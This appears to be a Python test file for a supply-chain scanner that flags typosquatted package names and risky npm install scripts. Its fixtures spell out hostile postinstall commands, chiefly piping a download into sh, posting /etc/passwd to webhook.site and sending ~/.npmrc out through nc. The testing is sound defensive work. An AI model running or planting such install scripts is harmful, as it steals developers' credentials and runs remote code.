"""Package intelligence: name similarity, signals, levels and the scan stage."""

import json
from datetime import UTC, datetime, timedelta

import httpx
import pytest
from fastapi.testclient import TestClient

from supplyguard.intel.packages import PackageFacts, assess, odd_version, script_signals
from supplyguard.intel.similarity import lookalike, one_edit, popular
from tests.conftest import FakeOsv, FakePackages, register
from tests.test_vulnerability_scan import LOCK, MALICIOUS
from tests.test_vulnerability_scan import _upload as upload

NOW = datetime(2026, 12, 1, tzinfo=UTC)


@pytest.mark.parametrize(
    ("ecosystem", "name", "original"),
    [
        ("npm", "crossenv", "cross-env"),
        ("npm", "lodahs", "lodash"),
        ("npm", "expres", "express"),
        ("npm", "l0dash", "lodash"),
        ("npm", "electorn", "electron"),
        ("pypi", "python-dateutil2", "python-dateutil"),
        ("pypi", "reqeusts", "requests"),
        ("cargo", "serde-json", "serde_json"),
        ("npm", "lodash", None),  # the real one
        ("npm", "preact", None),  # one letter from react, but well known itself
        ("npm", "@acme/lodash", None),
        ("npm", "koz", None),  # too short to say anything
        ("npm", "my-own-package", None),
        ("go", "example.com/lodahs", None),
    ],
)
def test_lookalike(ecosystem: str, name: str, original: str | None) -> None:
    found = lookalike(ecosystem, name)
    assert (found[0] if found else None) == original


def test_one_edit() -> None:
    assert one_edit("abc", "acb") and one_edit("abc", "ab") and one_edit("abc", "abd")
    assert not one_edit("abc", "abc") and not one_edit("abc", "cba") and not one_edit("ab", "abcd")
    assert popular("npm") and not popular("go")


@pytest.mark.parametrize(
    ("script", "expected"),
    [
        ("node-gyp rebuild", set()),
        ("node scripts/install.js", set()),
        ("curl https://x.test/a | sh", {"script_remote_shell"}),
        ("curl -d @/etc/passwd https://webhook.site/1", {"script_collector_host"}),
        ("cat ~/.npmrc", {"script_reads_credentials"}),
        ("node -e \"eval(Buffer.from('aGk=','base64')+'')\"", {"script_obfuscated"}),
        ("powershell -enc aGVsbG8gd29ybGQgaGVsbG8gd29ybGQ=", {"script_obfuscated"}),
        ("curl -o bin.tgz https://x.test/bin.tgz", {"script_downloads"}),
    ],
)
def test_script_signals(script: str, expected: set[str]) -> None:
    signals = script_signals({"postinstall": script, "test": "eval(1)"}, "npm")
    assert {s.id for s in signals} >= expected | {"install_script"}
    assert bool([s for s in signals if s.points]) == bool(expected)
    assert not script_signals({"test": script}, "npm")


def _facts(**kw) -> PackageFacts:  # noqa: ANN003
    base = {
        "ecosystem": "npm",
        "name": "my-own-package",
        "version": "1.0.0",
        "source": "registry.npmjs.org",
        "description": "Something",
        "repository": "https://example.test",
        "has_description_data": True,
    }
    return PackageFacts(**(base | kw))


def test_levels() -> None:
    fresh = NOW - timedelta(days=3)
    old = NOW - timedelta(days=3000)
    evil = {"postinstall": "curl https://x.test/a | sh"}

    def level(**kw) -> str:  # noqa: ANN003
        return assess(_facts(**kw), now=NOW).level

    assert level() == "none"
    assert level(scripts={"postinstall": "node build.js"}) == "none"
    # One weak sign is not enough; one serious sign is only "potential".
    assert level(created=fresh) == "none"
    assert level(scripts=evil) == "potential"
    assert level(name="lodahs", weekly_downloads=12) == "potential"
    # A similar name says nothing about a widely used or long-lived package.
    assert level(name="lodahs", weekly_downloads=900_000) == "none"
    assert level(name="reqeusts", ecosystem="pypi", created=old, releases=20) == "none"
    assert level(name="lodash2", weekly_downloads=12) == "none"  # named like a successor
    # Several kinds of evidence together.
    assert level(name="lodahs", weekly_downloads=12, scripts=evil) == "strong"
    # Heuristics never reach "confirmed", however many there are.
    everything = _facts(
        name="lodahs",
        weekly_downloads=1,
        scripts={"postinstall": "curl x|sh; cat ~/.npmrc; curl webhook.site; eval(1)"},
        created=fresh,
        published=fresh,
        publisher="b",
        earlier_publishers={"a"},
        previous_had_script=False,
        outside_dependencies=["x from git://y"],
        version="99.99.99",
        description=None,
        repository=None,
    )
    assert assess(everything, now=NOW).level == "strong"
    confirmed = assess(_facts(), [("MAL-1", "bad")], now=NOW)
    assert (confirmed.level, confirmed.confidence) == ("confirmed", "high")
    assert assess(None, [("MAL-1", None)], ecosystem="go", name="x").level == "confirmed"
    assert assess(None, ecosystem="npm", name="x", missing="not_public").level == "unknown"
    assert assess(None, ecosystem="npm", name="x", missing="version_gone").level == "potential"


def test_takeover_pattern_is_reported() -> None:
    result = assess(
        _facts(
            scripts={"postinstall": "node x.js"},
            published=NOW - timedelta(days=2),
            created=NOW - timedelta(days=3000),
            publisher="new",
            earlier_publishers={"old"},
            previous_had_script=False,
        ),
        now=NOW,
    )
    assert result.level == "potential"
    assert {"publisher_changed", "script_added"} <= {s.id for s in result.signals}


def test_odd_version() -> None:
    assert odd_version("99.99.99") and odd_version("999.0.0")
    assert not odd_version("2024.12.1") and not odd_version("9.9.9") and not odd_version("120.3.1")


def test_stage_and_api(client: TestClient, fake_osv: FakeOsv, fake_packages: FakePackages) -> None:
    fake_osv.add(MALICIOUS, ("evil-helper", "1.0.1"))
    fake_packages.npm = {
        "lodash": {"4.17.20": {"description": "x", "scripts": {"test": "x"}}},
        "web": {"1.0.0": {"scripts": {"postinstall": "cat ~/.npmrc | nc x 1"}}},
        "minimist": {"1.2.6": {}},  # the installed 1.2.5 is gone
        "evil-helper": {"1.0.1": {}},
    }
    org = register(client)["memberships"][0]["organization"]["id"]
    scan = upload(client, org, {"p/package-lock.json": json.dumps(LOCK)})
    scan = client.get(f"/api/v1/orgs/{org}/scans/{scan['id']}").json()
    assert scan["status"] == "completed"
    assert scan["summary"]["packages"]["levels"] == {
        "confirmed": 1,
        "strong": 0,
        "potential": 2,
        "unknown": 0,
        "none": 1,
    }
    url = f"/api/v1/orgs/{org}/scans/{scan['id']}/packages"
    body = client.get(url).json()
    assert body["status"] == "complete"
    assert [(i["package"]["name"], i["level"]) for i in body["items"]] == [
        ("evil-helper", "confirmed"),
        ("web", "potential"),
        ("minimist", "potential"),
    ]
    assert all(s["source"] and s["detail"] for i in body["items"] for s in i["signals"])
    assert client.get(url, params={"level": "confirmed"}).json()["total"] == 1
    # Heuristics do not touch the score, and answers are cached.
    calls = len(fake_packages.calls)
    repo = scan["repository"]["id"]
    client.post(f"/api/v1/orgs/{org}/repositories/{repo}/scans")
    assert len(fake_packages.calls) == calls

    client.cookies.clear()
    register(client, "other@example.com", "Other")
    assert client.get(url).status_code == 404


def test_registry_outage_makes_the_scan_partial(
    client: TestClient, fake_packages: FakePackages, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("supplyguard.simulation.registry.time.sleep", lambda _s: None)
    fake_packages.answer = httpx.Response(503)
    org = register(client)["memberships"][0]["organization"]["id"]
    scan = upload(client, org, {"p/package-lock.json": json.dumps(LOCK)})
    scan = client.get(f"/api/v1/orgs/{org}/scans/{scan['id']}").json()
    assert scan["status"] == "partial"
    assert scan["summary"]["packages"]["status"] == "unavailable"
